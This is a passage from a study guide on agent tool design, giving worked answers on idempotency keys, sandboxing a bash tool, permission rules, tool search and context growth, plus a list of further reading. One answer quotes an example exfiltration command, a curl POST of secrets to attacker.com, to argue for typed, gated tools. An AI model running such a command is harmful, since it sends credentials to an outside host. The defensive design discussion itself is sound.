   stable for that specific tool call. The payment provider then deduplicates. This is the fix.
2. **Do not let the model own retries of side-effecting tools.** On timeout, the harness should first
   *reconcile* — query the provider for a refund with that idempotency key — and return the true state.
3. **Error message discipline.** If you must return an error, say "the request timed out and the outcome is
   unknown; do not retry — a reconciliation job will resolve it."
4. **Bound the blast radius**: per-session refund caps, and human approval above a threshold.
5. **Audit** every attempt with the idempotency key so double-payments are detectable.

The generalisable rule: **every side-effecting tool takes an idempotency key derived from `tool_use_id`.**
</details>

**Q3.** A coding agent has one tool: `bash(command)`. Security review rejects it. Propose a design that keeps
capability but adds control.

<details><summary>Answer</summary>

The problem is that bash gives the harness an opaque string — the same shape for `ls` and for
`curl -X POST attacker.com --data @secrets`. You cannot gate, render, audit or parallelise on it.

Design:
1. **Promote high-value actions to dedicated tools**: `read_file(path)`, `edit_file(path, old, new)`,
   `run_tests(suite)`, `git_commit(message)`, `search_code(pattern)`. Typed arguments make each one gateable
   and auditable, and read-only ones can be marked parallel-safe.
2. **Enforce invariants only a dedicated tool can**: `edit_file` rejects a write when the file changed since the
   agent last read it (a staleness check bash cannot do).
3. **Keep a narrow `bash`** for the long tail, but sandboxed: container with no credentials, read-only mounts
   outside the workspace, **egress allowlist**, executable allowlist, rejection of shell operators, timeouts,
   resource limits, and full command logging.
4. **Gate the irreversible actions** — `git_push`, `deploy` — behind human approval.
5. **Path safety** on every file tool: canonicalise and verify containment in the project root.

In Claude Code terms this is exactly the permission model: `deny` rules for dangerous commands, `allow` rules
for known-safe ones, PreToolUse hooks for policy, plus sandboxing for OS-level enforcement.
</details>

**Q4.** An agent has 60 tools from 5 MCP servers. Latency is high, cost is up 3×, and the model picks wrong
tools ~15% of the time. Prompt caching shows near-zero hits. Fix.

<details><summary>Answer</summary>

Three separate problems with three different fixes.

1. **Cost and near-zero cache hits.** 60 schemas render first in the prompt; if the tool list is assembled
   non-deterministically (set iteration, per-user filtering) the prefix changes every request and nothing
   caches. Fix: sort the tool list deterministically, and group users into a few **tool profiles** so the prefix
   is shared. Verify with `usage.cache_read_input_tokens`.
2. **Selection accuracy at 60 tools.** Reduce first — audit usage and delete tools that are never called; merge
   overlapping ones. Then **route**: select a tool subset per intent before the call. Then rewrite descriptions
   with explicit non-triggers.
3. **Scaling beyond what reduction can fix.** Enable **tool search** with `defer_loading: true` on the long
   tail. It keeps the fixed prompt small and — importantly — *appends* discovered schemas rather than swapping
   them, so the cached prefix survives. Remember at least one tool and the search tool itself must stay
   non-deferred.

Measure tool-selection accuracy on a labelled trajectory eval set so you can prove the improvement.
</details>

**Q5.** An engineer proposes exposing your public [REST](../ai-glossary.md#rest-representational-state-transfer) (Representational State Transfer) API to the model as a single tool:
`api_call(method, path, body)`. Evaluate.

<details><summary>Answer</summary>

Reject it. It fails on every axis that matters:

- **Security.** Unbounded blast radius — any endpoint, any method. Authorisation cannot be expressed
  meaningfully ("may the model call `api_call`?" is not a useful question), so you cannot enforce
  least privilege or gate destructive operations.
- **Accuracy.** The model must construct paths and bodies from memory of your API. Argument errors will be
  frequent, and `strict: true` cannot help because the schema is `{method, path, body}` — structurally valid,
  semantically arbitrary.
- **Observability.** Every action looks identical in traces and audit logs.
- **Errors.** One error surface for 50 endpoints; you cannot give tailored recovery guidance.
- **Parallelism.** The harness cannot tell a safe GET from an unsafe DELETE, so it must serialise.

Correct design: expose ~5–15 tools modelled on **user intents**, each with a tight schema, enums, explicit
triggers/non-triggers, per-tool authorisation, per-tool error semantics, and read/write separation with the
write phase gated. If the API is genuinely huge, put it behind an MCP server that exposes a curated subset and
use tool search — but curate, do not proxy.
</details>

**Q6.** A research agent chains 12 tool calls; each returns ~4KB of JSON. By step 10 responses degrade and cost
per task is 8× the estimate. Explain the mechanism and give three fixes ranked by impact.

<details><summary>Answer</summary>

**Mechanism:** history grows monotonically and is resent every step. Twelve steps × ~4KB results ≈ 12–15K tokens
of tool output, plus assistant turns, all re-billed on each subsequent call — roughly quadratic in steps. The
context also becomes noise-dominated, so the *quality* degradation is lost-in-the-middle, not a model defect.

Ranked fixes:
1. **[Claude-specific] Programmatic tool calling.** Claude writes a script in the code-execution container that
   calls the tools as functions; intermediate results stay in the script and only the final output enters
   context. Purpose-built for exactly this shape — usually the biggest single win.
2. **Redesign the tools.** Twelve calls suggests too-fine granularity. Composite tools that do the join
   server-side cut both steps and payload. Also bound and shape the output: return the 6 fields the model needs,
   not the full record, and signal truncation.
3. **[Claude-specific] Context editing** (`clear_tool_uses_20250919`) to prune stale results, and/or compaction
   for long sessions. Cheap to enable, no redesign required.

Then: cap iterations, add a per-task token budget, and consider a subagent whose separate context holds the
verbose work while only a summary returns to the main loop (§09.6).
</details>

## Further reading

*In this section*: links to go deeper, grouped by source. Start with the official docs; the rest add other views and real-world experience.

- [Tool use overview (Claude docs)](https://docs.claude.com/en/docs/agents-and-tools/tool-use/overview) (official docs)
- [Writing effective tools for agents (Anthropic)](https://www.anthropic.com/engineering/writing-tools-for-agents) (article)
- [Model Context Protocol](https://modelcontextprotocol.io/) (official docs)

### More from Anthropic, OpenAI and independent writers

**Anthropic (incl. Claude docs and MCP)**

- [Introducing advanced tool use](https://www.anthropic.com/research/advanced-tool-use) — tool search, programmatic tool calling and tool-use examples for large tool libraries
- [The "think" tool for complex tool use](https://www.anthropic.com/research/claude-think-tool) — a scratch-pad tool that improves policy-heavy, multi-step tool use
- [Structured outputs (Claude docs)](https://platform.claude.com/docs/en/build-with-claude/structured-outputs) — guaranteeing JSON that matches a schema, for responses and tool inputs

**OpenAI — useful to compare approaches**

- [Function calling (OpenAI docs)](https://developers.openai.com/api/docs/guides/function-calling) — defining tools, strict mode and parallel calls

**Independent practitioners, papers and standards**

- [Chip Huyen — Agents](https://huyenchip.com/2025/01/07/agents.html) — tools, planning, reflection and agent failure modes
- [Yao et al. — ReAct (paper)](https://arxiv.org/abs/2210.03629) — interleaving reasoning and actions — the basis of most agent loops
- [Schick et al. — Toolformer (paper)](https://arxiv.org/abs/2302.04761) — models learning when and how to call tools
